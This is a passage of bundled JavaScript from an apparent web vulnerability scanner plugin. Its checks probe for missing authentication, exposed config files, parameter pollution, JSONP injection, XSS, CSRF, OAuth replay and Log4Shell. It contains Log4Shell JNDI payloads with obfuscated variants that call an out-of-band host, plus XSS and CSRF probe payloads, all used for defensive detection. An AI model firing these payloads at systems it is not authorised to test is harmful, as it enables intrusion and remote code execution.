      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "subdomain-takeover-dns",
      name: "Subdomain Takeover Fingerprint",
      description: "Detects response fingerprints of unclaimed third-party services that may allow subdomain takeover",
      type: "passive",
      tags: [Tags.SUBDOMAIN_TAKEOVER, Tags.INFRASTRUCTURE],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/unauth-api-access/index.ts
function hasAuth(request) {
  const auth = request.getHeader("authorization");
  const cookie = request.getHeader("cookie");
  return auth !== void 0 && auth.length > 0 || cookie !== void 0 && cookie.length > 0;
}
var unauth_api_access_default = defineCheck(({ step }) => {
  step("prepare", (state, context) => {
    const { response } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const baselineStatus = response.getCode();
    if (baselineStatus < 200 || baselineStatus >= 300) {
      return done({ state });
    }
    const baselineLength = response.getBody()?.toText()?.length ?? 0;
    return continueWith({
      nextStep: "stripAuth",
      state: { baselineStatus, baselineLength }
    });
  });
  step("stripAuth", async (state, context) => {
    try {
      const spec = context.target.request.toSpec();
      spec.removeHeader("Authorization");
      spec.removeHeader("Cookie");
      const { request: testRequest, response: testResponse } = await context.sdk.requests.send(spec);
      if (testResponse !== void 0) {
        const status = testResponse.getCode();
        const length = testResponse.getBody()?.toText()?.length ?? 0;
        const sameStatus = status >= 200 && status < 300;
        const similarLength = state.baselineLength === 0 ? length === 0 : Math.abs(length - state.baselineLength) / state.baselineLength <= 0.1;
        if (sameStatus && similarLength) {
          return done({
            findings: [
              {
                name: "Endpoint Accessible Without Authentication",
                description: `The request carried authentication (\`Authorization\` and/or \`Cookie\`). After removing those credentials the endpoint still returned status \`${status}\` with a nearly identical body (baseline ${state.baselineLength} bytes vs ${length} bytes).

This indicates authentication is not enforced server-side \u2014 a broken authentication / access-control weakness.`,
                severity: Severity.HIGH,
                correlation: {
                  requestID: testRequest.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    } catch {
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "unauth-api-access",
      name: "Broken Authentication Enforcement",
      description: "Resends authenticated requests without credentials to detect endpoints that do not enforce authentication",
      type: "active",
      tags: [Tags.AUTH, Tags.ACCESS_CONTROL, Tags.API],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: 2
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    when: (target) => hasAuth(target.request),
    initState: () => ({ baselineStatus: 0, baselineLength: 0 })
  };
});

// packages/backend/src/checks/cookie-samesite/index.ts
function parseCookieName(setCookie) {
  const eqIndex = setCookie.indexOf("=");
  if (eqIndex === -1) return setCookie.trim();
  return setCookie.substring(0, eqIndex).trim();
}
function hasSameSite(setCookie) {
  return /;\s*samesite\s*=/i.test(setCookie);
}
function getSameSiteValue(setCookie) {
  const match = setCookie.match(/;\s*samesite\s*=\s*(\w+)/i);
  return match?.[1]?.toLowerCase();
}
function hasSecureFlag(setCookie) {
  return /;\s*secure\b/i.test(setCookie);
}
var cookie_samesite_default = defineCheck(({ step }) => {
  step("checkCookies", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const setCookieHeaders = response.getHeader("set-cookie");
    if (setCookieHeaders === void 0 || setCookieHeaders.length === 0) {
      return done({ state });
    }
    const findings = [];
    for (const header of setCookieHeaders) {
      const cookieName3 = parseCookieName(header);
      if (cookieName3 === "") continue;
      if (!hasSameSite(header)) {
        findings.push({
          name: `Missing SameSite attribute on cookie '${cookieName3}'`,
          description: `The cookie \`${cookieName3}\` does not have the \`SameSite\` attribute set. Without this attribute, the browser defaults to \`SameSite=Lax\` in modern browsers, but older browsers may treat it as \`None\`, making the cookie susceptible to cross-site request forgery (CSRF) attacks.

**Set-Cookie header:**
\`\`\`
${header}
\`\`\``,
          severity: Severity.LOW,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      } else {
        const sameSiteValue = getSameSiteValue(header);
        if (sameSiteValue === "none" && !hasSecureFlag(header)) {
          findings.push({
            name: `SameSite=None without Secure on cookie '${cookieName3}'`,
            description: `The cookie \`${cookieName3}\` has \`SameSite=None\` but lacks the \`Secure\` flag. Browsers will reject cookies with \`SameSite=None\` that are not also marked \`Secure\`, but this misconfiguration indicates the developer intended cross-site usage without proper transport security.

**Set-Cookie header:**
\`\`\`
${header}
\`\`\``,
            severity: Severity.MEDIUM,
            correlation: {
              requestID: request.getId(),
              locations: []
            }
          });
        }
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "cookie-samesite",
      name: "Cookie SameSite Attribute",
      description: "Detects cookies missing the SameSite attribute or using SameSite=None without the Secure flag",
      type: "passive",
      tags: [Tags.COOKIES, Tags.CSRF],
      severities: [Severity.MEDIUM, Severity.LOW],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/htaccess-disclosure/index.ts
var PROBES = [
  {
    path: "/.htaccess",
    patterns: [/RewriteRule/i, /RewriteCond/i, /AuthType/i, /Deny from/i, /Order\s+(allow|deny)/i],
    label: ".htaccess configuration"
  },
  {
    path: "/.htpasswd",
    patterns: [/^[a-zA-Z0-9._-]+:\$[a-zA-Z0-9]+\$/m, /^[a-zA-Z0-9._-]+:\{[A-Z]+\}/m],
    label: ".htpasswd credentials"
  },
  {
    path: "/web.config",
    patterns: [/<configuration>/i, /<system\.web>/i, /<system\.webServer>/i],
    label: "IIS web.config"
  },
  {
    path: "/crossdomain.xml",
    patterns: [/<cross-domain-policy>/i],
    label: "Flash crossdomain.xml"
  },
  {
    path: "/clientaccesspolicy.xml",
    patterns: [/<access-policy>/i, /<cross-domain-access>/i],
    label: "Silverlight clientaccesspolicy.xml"
  },
  {
    path: "/WEB-INF/web.xml",
    patterns: [/<web-app/i, /<servlet/i],
    label: "Java WEB-INF/web.xml"
  },
  {
    path: "/META-INF/MANIFEST.MF",
    patterns: [/Manifest-Version/i, /Main-Class/i],
    label: "Java META-INF/MANIFEST.MF"
  }
];
var htaccess_disclosure_default = defineCheck(({ step }) => {
  step("probeFiles", async (state, context) => {
    if (state.probes.length === 0) {
      return done({ state });
    }
    const [current, ...remaining] = state.probes;
    if (current === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setPath(current.path);
      spec.setMethod("GET");
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const statusCode = response.getCode();
        const body = response.getBody()?.toText() ?? "";
        if (statusCode === 200 && body.length > 0) {
          const matched = current.patterns.some((pattern) => pattern.test(body));
          if (matched) {
            return done({
              findings: [
                {
                  name: `Exposed Configuration: ${current.label}`,
                  description: `The file at \`${current.path}\` is publicly accessible and contains configuration data.

This may expose sensitive server configuration, authentication credentials, or application internals.`,
                  severity: Severity.MEDIUM,
                  correlation: {
                    requestID: request.getId(),
                    locations: []
                  }
                }
              ],
              state: { probes: remaining }
            });
          }
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "probeFiles",
      state: { probes: remaining }
    });
  });
  return {
    metadata: {
      id: "htaccess-disclosure",
      name: "Configuration File Disclosure",
      description: "Detects exposed .htaccess, web.config, crossdomain.xml, and Java deployment descriptors",
      type: "active",
      tags: [Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: PROBES.length
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({
      probes: [...PROBES]
    })
  };
});

// packages/backend/src/checks/http-param-pollution/index.ts
var http_param_pollution_default = defineCheck(({ step }) => {
  step("baseline", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    const baselineBodyLength = context.target.response?.getBody()?.toText()?.length ?? 0;
    return continueWith({
      nextStep: "testParams",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0,
        baselineBodyLength
      }
    });
  });
  step("testParams", async (state, context) => {
    if (state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const param = state.testParams[state.currentParamIndex];
    if (param === void 0) {
      return done({ state });
    }
    const spec = context.target.request.toSpec();
    const currentQuery = context.target.request.getQuery();
    const duplicateValue = param.value + "_hpp_test";
    const hppParam = `${encodeURIComponent(param.name)}=${encodeURIComponent(duplicateValue)}`;
    const newQuery = currentQuery ? currentQuery + "&" + hppParam : hppParam;
    spec.setQuery(newQuery);
    try {
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const responseBody = response.getBody()?.toText() ?? "";
        const responseLength = responseBody.length;
        const lengthDiff = Math.abs(responseLength - state.baselineBodyLength);
        const hasDuplicate = responseBody.includes(duplicateValue);
        if (hasDuplicate && lengthDiff > 10) {
          return done({
            findings: [
              {
                name: `HTTP Parameter Pollution in '${param.name}'`,
                description: `Parameter \`${param.name}\` in ${param.source} is susceptible to HTTP parameter pollution. Duplicating the parameter with value \`${duplicateValue}\` resulted in a different response (body length changed by ${lengthDiff} bytes), and the duplicate value appeared in the response.

Different server-side technologies handle duplicate parameters differently (first wins, last wins, concatenation), which can be exploited to bypass input validation or WAF rules.`,
                severity: Severity.LOW,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "testParams",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
  });
  return {
    metadata: {
      id: "http-param-pollution",
      name: "HTTP Parameter Pollution",
      description: "Detects HTTP parameter pollution by duplicating query and body parameters and comparing responses",
      type: "active",
      tags: [Tags.PARAMETER_POLLUTION, Tags.INPUT_VALIDATION],
      severities: [Severity.LOW],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0,
      baselineBodyLength: 0
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/checks/jsonp-callback/index.ts
var CALLBACK_PARAM_NAMES = ["callback", "cb", "jsonp", "jsonpcallback", "func", "fn"];
var CANARY = "evil_callback_12345";
var jsonp_callback_default = defineCheck(({ step }) => {
  step("findCallbackParams", (state, context) => {
    const allParams = extractParameters2(context);
    const callbackParams = allParams.filter(
      (param) => CALLBACK_PARAM_NAMES.includes(param.name.toLowerCase())
    );
    if (callbackParams.length === 0) {
      const responseBody = context.target.response?.getBody()?.toText();
      if (responseBody !== void 0 && /\w+\s*\(/.test(responseBody)) {
        const queryParams = allParams.filter((p) => p.source === "query");
        if (queryParams.length > 0) {
          return continueWith({
            nextStep: "testCallback",
            state: { testParams: queryParams, currentParamIndex: 0 }
          });
        }
      }
      return done({ state });
    }
    return continueWith({
      nextStep: "testCallback",
      state: { testParams: callbackParams, currentParamIndex: 0 }
    });
  });
  step("testCallback", async (state, context) => {
    if (state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const param = state.testParams[state.currentParamIndex];
    if (param === void 0) {
      return done({ state });
    }
    try {
      const spec = param.inject(CANARY);
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const body = response.getBody()?.toText() ?? "";
        if (body.includes(CANARY + "(")) {
          return done({
            findings: [
              {
                name: `JSONP Callback Injection in parameter '${param.name}'`,
                description: `Parameter \`${param.name}\` controls a JSONP callback function name. An attacker can use this to exfiltrate data cross-origin.

**Payload used:**
\`\`\`
${CANARY}
\`\`\`

The response contained \`${CANARY}(\` confirming the callback is reflected.`,
                severity: Severity.MEDIUM,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "testCallback",
      state: { ...state, currentParamIndex: state.currentParamIndex + 1 }
    });
  });
  return {
    metadata: {
      id: "jsonp-callback",
      name: "JSONP Callback Injection",
      description: "Detects JSONP endpoints that allow callback function name injection",
      type: "active",
      tags: [Tags.XSS, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0
    }),
    when: (target) => {
      const query = target.request.getQuery();
      return query !== void 0 && query !== "";
    }
  };
});

// packages/backend/src/checks/log4shell/index.ts
var PAYLOAD_TEMPLATES = [
  (host) => `\${jndi:ldap://${host}/x}`,
  (host) => `\${jndi:dns://${host}/x}`,
  (host) => `\${\${lower:j}ndi:\${lower:l}dap://${host}/x}`,
  (host) => `\${\${::-j}\${::-n}\${::-d}\${::-i}:\${::-l}\${::-d}\${::-a}\${::-p}://${host}/x}`
];
var INJECTABLE_HEADERS = [
  "User-Agent",
  "Referer",
  "X-Forwarded-For",
  "X-Api-Version",
  "X-Request-Id",
  "Origin",
  "Accept-Language"
];
var ERROR_SIGNATURES2 = [
  "log4j",
  "Log4j",
  "JndiLookup",
  "InitialContext",
  "JndiManager",
  "org.apache.logging.log4j",
  "NamingException",
  "javax.naming"
];
function targetLabel(target) {
  return target.kind === "parameter" ? `parameter '${target.param.name}'` : `header '${target.headerName}'`;
}
function createLog4ShellCheck(providerFactory = createOobProvider) {
  return defineCheck(({ step }) => {
    step("build", (state, context) => {
      const targets = [];
      for (const param of extractParameters2(context)) targets.push({ kind: "parameter", param });
      for (const headerName of INJECTABLE_HEADERS) targets.push({ kind: "header", headerName });
      if (targets.length === 0) return done({ state });
      return continueWith({ nextStep: "health", state: { ...state, targets, targetIndex: 0, payloadIndex: 0 } });
    });
    step("health", async (state, context) => {
      const motor = context.config.motor;
      if (motor === void 0) return continueWith({ nextStep: "probe", state: { ...state, oob: false, host: "" } });
      try {
        const provider = await providerFactory(motor.oob);
        const healthy = await provider.healthCheck(provider.zone);
        if (healthy) {
          const host = provider.createUniqueHost("log4shell", "log4shell");
          return continueWith({ nextStep: "probe", state: { ...state, oob: true, host } });
        }
      } catch {
      }
      return continueWith({ nextStep: "probe", state: { ...state, oob: false, host: "" } });
    });
    step("probe", async (state, context) => {
      if (state.targetIndex >= state.targets.length) return done({ state });
      const target = state.targets[state.targetIndex];
      if (target === void 0) return done({ state });
      if (state.payloadIndex >= PAYLOAD_TEMPLATES.length) {
        return continueWith({ nextStep: "probe", state: { ...state, targetIndex: state.targetIndex + 1, payloadIndex: 0 } });
      }
      const callbackHost = state.oob ? `t${state.targetIndex}.${state.host}` : "127.0.0.1";
      const payload = PAYLOAD_TEMPLATES[state.payloadIndex](callbackHost);
      const label = targetLabel(target);
      let spec;
      if (target.kind === "parameter") {
        spec = target.param.inject(target.param.value + payload);
      } else {
        spec = context.target.request.toSpec();
        spec.setHeader(target.headerName, payload);
      }
      try {
        const { request, response } = await context.sdk.requests.send(spec);
        if (state.oob) {
          const motor = context.config.motor;
          const provider = await providerFactory(motor.oob);
          const events = await pollEventsSince(
            provider,
            motor.oob,
            provider.zone,
            Date.now() - 5e3,
            (event) => event.hostname === callbackHost || event.hostname.endsWith(`.${state.host}`)
          );
          if (events.length > 0) {
            return done({
              findings: [{
                name: `Log4Shell (CVE-2021-44228) in ${label}`,
                description: `A unique JNDI callback was received after injecting a Log4j lookup via ${label}, confirming server-side evaluation of attacker-controlled \`\${jndi:...}\` \u2014 remote code execution.

**Payload:**
\`\`\`
${payload}
\`\`\`

Callback host: ${callbackHost}
Request ID: ${request.getId()}`,
                severity: Severity.CRITICAL,
                validationStatus: "validated",
                correlation: { requestID: request.getId(), locations: [] }
              }],
              state
            });
          }
        }
        const body = response?.getBody()?.toText() ?? "";
        const sig = ERROR_SIGNATURES2.find((signature) => body.includes(signature));
        if (sig !== void 0) {
          return done({
            findings: [{
              name: `Potential Log4Shell (in-band signal) in ${label}`,
              description: `A Log4j/JNDI error signature (\`${sig}\`) surfaced after injecting a lookup via ${label}. This indicates Log4j is in the request path but does not, on its own, prove code execution. Confirm with an out-of-band callback.

**Payload:**
\`\`\`
${payload}
\`\`\``,
              severity: Severity.HIGH,
              validationStatus: "suspected",
              correlation: { requestID: request.getId(), locations: [] }
            }],
            state
          });
        }
      } catch {
      }
      return continueWith({ nextStep: "probe", state: { ...state, payloadIndex: state.payloadIndex + 1 } });
    });
    return {
      metadata: {
        id: "log4shell",
        name: "Log4Shell (CVE-2021-44228)",
        description: "Confirms Log4j JNDI injection via a unique OOB callback (parameters and headers); falls back to in-band signatures as a candidate",
        type: "active",
        tags: [Tags.LOG4J, Tags.RCE, Tags.INJECTION],
        severities: [Severity.CRITICAL, Severity.HIGH],
        aggressivity: { minRequests: 1, maxRequests: "Infinity" }
      },
      dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
      initState: () => ({ targets: [], targetIndex: 0, payloadIndex: 0, host: "", oob: false }),
      when: () => true
    };
  });
}
var log4shell_default = createLog4ShellCheck();

// packages/backend/src/services/browser/service.ts
var BrowserService = class {
  constructor(config) {
    this.config = config;
  }
  profileDirectory = "";
  closed = false;
  pages = /* @__PURE__ */ new Set();
  async open(_url) {
    void this.config;
    void this.pages;
    throw new Error("Headless browser automation is not available in the Caido sandbox runtime");
  }
  async close() {
    this.closed = true;
    this.pages.clear();
  }
};

// packages/backend/src/checks/_definitions/client-identity.ts
var defaultBrowserFactory = (config) => new BrowserService(config);
function createXssCheck(browserFactory = defaultBrowserFactory) {
  return defineCheck(({ step }) => {
    step("browser", async (state, context) => {
      if (context.config.motor?.browser.enabled === false) {
        const reflTarget = new URL(context.target.request.getUrl());
        const reflParam = reflTarget.searchParams.keys().next().value;
        if (reflParam === void 0) return done({ state });
        const reflMarker = newMarker("xss");
        const canary = `'"></${reflMarker}>`;
        reflTarget.searchParams.set(reflParam, canary);
        const reflSpec = context.target.request.toSpec();
        reflSpec.setQuery(reflTarget.searchParams.toString());
        const reflSent = await context.sdk.requests.send(reflSpec);
        const reflBody = reflSent.response?.getBody()?.toText() ?? "";
        if (!reflBody.includes(canary)) return done({ state });
        return done({
          findings: [{
            name: "Reflected input without output encoding (XSS-prone)",
            description: `The parameter \`${reflParam}\` was reflected into the response verbatim, including \`<\`, \`>\`, \`"\` and \`'\`. Browser execution is not confirmed in the Caido sandbox runtime; confirm the HTML/JS context manually.

Parameter: ${reflParam}
Canary: ${canary}`,
            severity: Severity.MEDIUM,
            validationStatus: "suspected",
            correlation: { requestID: reflSent.request.getId(), locations: [] }
          }],
          state
        });
      }
      const marker = newMarker("xss");
      const target = new URL(context.target.request.getUrl());
      const parameter = target.searchParams.keys().next().value ?? "offensia_probe";
      const baselineUrl = target.toString();
      const payload = `<img src=x onerror="window.__offensia_xss_proof='${marker}'">`;
      target.searchParams.set(parameter, payload);
      const browser = browserFactory(context.config.motor.browser);
      const page = await browser.open(baselineUrl);
      try {
        const baseline = await page.evaluate("window.__offensia_xss_proof");
        if (baseline === marker) return done({ state });
        await page.navigate(target.toString());
        const executed = await page.evaluate("window.__offensia_xss_proof");
        if (executed !== marker) return done({ state });
        return done({
          findings: [{
            name: "Cross-Site Scripting confirmed in browser",
            description: `The inert payload executed after navigation and set the expected marker. The baseline did not contain that marker.

Parameter: ${parameter}
Probe URL: ${target.toString()}`,
            severity: Severity.HIGH,
            validationStatus: "validated",
            correlation: { requestID: context.target.request.getId(), locations: [] }
          }],
          state
        });
      } finally {
        await page.close();
        await browser.close();
      }
    });
    return {
      metadata: {
        id: "reflected-xss-advanced",
        name: "Reflected and DOM XSS",
        description: "Requires execution in the isolated browser instead of reflection",
        type: "active",
        tags: [Tags.XSS],
        severities: [Severity.HIGH, Severity.MEDIUM],
        aggressivity: { minRequests: 1, maxRequests: 2 },
        requiredCapabilities: ["browser"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
    };
  });
}
var reflectedXssAdvanced = createXssCheck();
function createStoredXssCheck(browserFactory = defaultBrowserFactory) {
  return defineCheck(({ step }) => {
    step("browser", async (state, context) => {
      if (context.config.motor?.browser.enabled === false) {
        const sa = context.config.motor?.identities.accountARequestID;
        const sb = context.config.motor?.identities.accountBRequestID;
        if (!sa || !sb) return done({ state });
        const [aEntry, bEntry] = await Promise.all([context.sdk.requests.get(sa), context.sdk.requests.get(sb)]);
        if (!aEntry || !bEntry) return done({ state });
        const storedMarker = newMarker("stored-xss");
        const storedCanary = `'"></${storedMarker}>`;
        const sSpec = aEntry.request.toSpec();
        if (aEntry.request.getMethod().toUpperCase() === "GET") {
          const q = new URLSearchParams(aEntry.request.getQuery());
          q.set("offensia_stored", storedCanary);
          sSpec.setQuery(q.toString());
        } else {
          const q = new URLSearchParams(aEntry.request.getBody()?.toText() ?? "");
          q.set("offensia_stored", storedCanary);
          sSpec.setBody(q.toString(), { updateContentLength: true });
        }
        const beforeBody = (await context.sdk.requests.send(bEntry.request.toSpec())).response?.getBody()?.toText() ?? "";
        if (beforeBody.includes(storedCanary)) return done({ state });
        await context.sdk.requests.send(sSpec);
        const afterSent = await context.sdk.requests.send(bEntry.request.toSpec());
        const afterBody = afterSent.response?.getBody()?.toText() ?? "";
        if (!afterBody.includes(storedCanary)) return done({ state });
        return done({
          findings: [{
            name: "Stored input reflected cross-account without encoding (XSS-prone)",
            description: `Content stored through account A was reflected verbatim in account B's view, including \`<\`, \`>\`, \`"\` and \`'\`. Browser execution is not confirmed in the Caido sandbox runtime; confirm the context manually.

View request: ${afterSent.request.getId()}`,
            severity: Severity.MEDIUM,
            validationStatus: "suspected",
            correlation: { requestID: afterSent.request.getId(), locations: [] }
          }],
          state
        });
      }
      const accountAID = context.config.motor?.identities.accountARequestID;
      const accountBID = context.config.motor?.identities.accountBRequestID;
      if (!accountAID || !accountBID) return done({ state });
      const [accountA, accountB] = await Promise.all([
        context.sdk.requests.get(accountAID),
        context.sdk.requests.get(accountBID)
      ]);
      if (!accountA || !accountB) return done({ state });
      const marker = newMarker("stored-xss");
      const payload = `<img src=x onerror="window.__offensia_stored_proof='${marker}'">`;
      const storeSpec = accountA.request.toSpec();
      if (accountA.request.getMethod().toUpperCase() === "GET") {
        const params = new URLSearchParams(accountA.request.getQuery());
        params.set("offensia_stored", payload);
        storeSpec.setQuery(params.toString());
      } else {
        const params = new URLSearchParams(accountA.request.getBody()?.toText() ?? "");
        params.set("offensia_stored", payload);
        storeSpec.setBody(params.toString(), { updateContentLength: true });
      }
      const browser = browserFactory(context.config.motor.browser);
      const viewUrl = accountB.request.getUrl();
      const page = await browser.open("about:blank");
      try {
        const cookies = accountB.request.getHeader("Cookie") ?? [];
        for (const header of cookies) {
          for (const pair of header.split(";")) {
            const separator = pair.indexOf("=");
            if (separator <= 0) continue;
            await page.setCookie(pair.slice(0, separator).trim(), pair.slice(separator + 1).trim(), viewUrl);
          }
        }
        await page.navigate(viewUrl);
        const baseline = await page.evaluate("window.__offensia_stored_proof");
        if (baseline === marker) return done({ state });
        const { request: storeRequest } = await context.sdk.requests.send(storeSpec);
        await page.navigate(viewUrl);
        const executed = await page.evaluate("window.__offensia_stored_proof");
        if (executed !== marker) return done({ state });
        return done({
          findings: [{
            name: "Stored XSS confirmed through second account",
            description: `Content stored through the first test account executed in the second account's browser view. The second account had no such marker before storage.

View URL: ${viewUrl}`,
            severity: Severity.HIGH,
            validationStatus: "validated",
            correlation: { requestID: storeRequest.getId(), locations: [] }
          }],
          state
        });
      } finally {
        await page.close();
        await browser.close();
      }
    });
    return {
      metadata: {
        id: "stored-xss-detection",
        name: "Stored XSS Detection",
        description: "Confirms stored XSS through a second test account",
        type: "active",
        tags: [Tags.XSS],
        severities: [Severity.HIGH, Severity.MEDIUM],
        aggressivity: { minRequests: 1, maxRequests: 2 },
        requiredCapabilities: ["browser", "identity"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
    };
  });
}
var storedXssDetection = createStoredXssCheck();
function createCsrfCheck(browserFactory = defaultBrowserFactory) {
  return defineCheck(({ step }) => {
    step("browser", async (state, context) => {
      if (context.config.motor?.browser.enabled === false) {
        const method = context.target.request.getMethod().toUpperCase();
        if (!["POST", "PUT", "DELETE", "PATCH"].includes(method)) return done({ state });
        const req = context.target.request;
        const usesCookieAuth = (req.getHeader("Cookie") ?? []).length > 0;
        if (!usesCookieAuth) return done({ state });
        const bodyText = req.getBody()?.toText() ?? "";
        const query = req.getQuery();
        const hasToken = /csrf|xsrf|authenticity_token|__requestverificationtoken|anti-?csrf/i.test(`${bodyText}
${query}`) || (req.getHeader("X-CSRF-Token") ?? []).length > 0 || (req.getHeader("X-XSRF-Token") ?? []).length > 0 || (req.getHeader("Anti-CSRF-Token") ?? []).length > 0;
        if (hasToken) return done({ state });
        const probe = context.target.response ?? (await context.sdk.requests.send(req.toSpec())).response;
        const setCookies = probe?.getHeader("Set-Cookie") ?? [];
        const sameSiteProtected = setCookies.some((cookie) => /samesite=(lax|strict)/i.test(cookie));
        if (sameSiteProtected) return done({ state });
        return done({
          findings: [{
            name: "State-changing request without anti-CSRF token",
            description: `A ${method} request authenticates with cookies, carries no anti-CSRF token, and no SameSite=Lax/Strict protection was observed on the session cookie. Cross-origin exploitation was not confirmed in the Caido sandbox runtime; verify manually.

Target: ${req.getUrl()}`,
            severity: Severity.MEDIUM,
            validationStatus: "suspected",
            correlation: { requestID: req.getId(), locations: [] }
          }],
          state
        });
      }
      const readID = context.config.motor?.identities.syntheticObjectRequestIDs[0];
      if (!readID) return done({ state });
      const readEntry = await context.sdk.requests.get(readID);
      if (!readEntry || readEntry.request.getMethod().toUpperCase() !== "GET") return done({ state });
      const baseline = await context.sdk.requests.send(readEntry.request.toSpec());
      const baselineBody = baseline.response?.getBody()?.toText() ?? "";
      const marker = newMarker("csrf");
      if (baselineBody.includes(marker)) return done({ state });
      const body = new URLSearchParams(context.target.request.getBody()?.toText() ?? "");
      body.set("offensia_csrf", marker);
      const targetUrl = context.target.request.getUrl();
      const browser = browserFactory(context.config.motor.browser);
      const page = await browser.open("about:blank");
      try {
        const result4 = await page.evaluate(`(async () => {
          try {
            await fetch(${JSON.stringify(targetUrl)}, {
              method: "POST",
              mode: "no-cors",
              credentials: "include",
              headers: { "Content-Type": "application/x-www-form-urlencoded" },
              body: ${JSON.stringify(body.toString())}
            });
            return { sent: true };
          } catch (error) {
            return { sent: false, error: String(error) };
          }
        })()`);
        if (!result4?.sent) return done({ state });
        const after = await context.sdk.requests.send(readEntry.request.toSpec());
        const afterBody = after.response?.getBody()?.toText() ?? "";
        if (!afterBody.includes(marker) || baselineBody.includes(marker)) return done({ state });
        return done({
          findings: [{
            name: "CSRF state change confirmed",
            description: `A cross-origin request created the synthetic marker ${marker}; an independent read returned that marker. The baseline read did not contain it.

Target: ${targetUrl}
Read request: ${after.request.getId()}`,
            severity: Severity.HIGH,
            validationStatus: "validated",
            correlation: { requestID: after.request.getId(), locations: [] }
          }],
          state
        });
      } finally {
        await page.close();
        await browser.close();
      }
    });
    return {
      metadata: {
        id: "csrf-missing",
        name: "Cross-Site Request Forgery",
        description: "Requires an actual state change on a synthetic object",
        type: "active",
        tags: [Tags.CSRF],
        severities: [Severity.HIGH, Severity.MEDIUM],
        aggressivity: { minRequests: 1, maxRequests: 2 },
        requiredCapabilities: ["browser", "identity"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
    };
  });
}
var csrfMissing = createCsrfCheck();
var oauthOidc = defineCheck(({ step }) => {
  step("replay", async (state, context) => {
    const spec = context.target.request.toSpec();
    const first = await context.sdk.requests.send(spec);
    const firstBody = first.response?.getBody()?.toText() ?? "";
    if (!firstBody.includes('"access_token"')) return done({ state });
    const second = await context.sdk.requests.send(spec);
    const secondBody = second.response?.getBody()?.toText() ?? "";
    if (!secondBody.includes('"access_token"')) return done({ state });
    return done({
      findings: [{
        name: "OAuth authorization code replay accepted",
        description: `Replaying the same authorization response produced an access token twice. This demonstrates replay acceptance, not a redirect, nonce or PKCE finding.

First request: ${first.request.getId()}
Replay request: ${second.request.getId()}`,
        severity: Severity.CRITICAL,
        validationStatus: "validated",
        correlation: { requestID: second.request.getId(), locations: [] }
      }],
      state
    });
  });
  return {
    metadata: {
      id: "oauth-oidc",
      name: "OAuth/OIDC/SAML Flow Security",
      description: "Checks authorization-code replay with an independent repeated request",
      type: "active",
      tags: [Tags.AUTH],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 2, maxRequests: 2 },
      requiredCapabilities: ["identity"]
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build()
  };
});
var sessionLifecycle = defineCheck(({ step }) => {
  step("replay", async (state, context) => {
    const accountID = context.config.motor?.identities.accountARequestID;
    if (!accountID) return done({ state });
    const account = await context.sdk.requests.get(accountID);
    if (!account) return done({ state });
    const authenticated = /["']?authenticated["']?\s*:\s*true/i;
    const baseline = await context.sdk.requests.send(account.request.toSpec());
    if (!authenticated.test(baseline.response?.getBody()?.toText() ?? "")) return done({ state });
    await context.sdk.requests.send(context.target.request.toSpec());
    const replay = await context.sdk.requests.send(account.request.toSpec());
    if (!authenticated.test(replay.response?.getBody()?.toText() ?? "")) return done({ state });
    return done({
      findings: [{
        name: "Session non-revocation after logout",
        description: `The protected request remained authenticated after the logout request. This is non-revocation, not an expired-token finding.

Baseline: ${baseline.request.getId()}
Replay: ${replay.request.getId()}`,
        severity: Severity.HIGH,
        validationStatus: "validated",
        correlation: { requestID: replay.request.getId(), locations: [] }
      }],
      state
    });
  });
  return {
    metadata: {
      id: "session-lifecycle",
      name: "Session Lifecycle and Revocation",
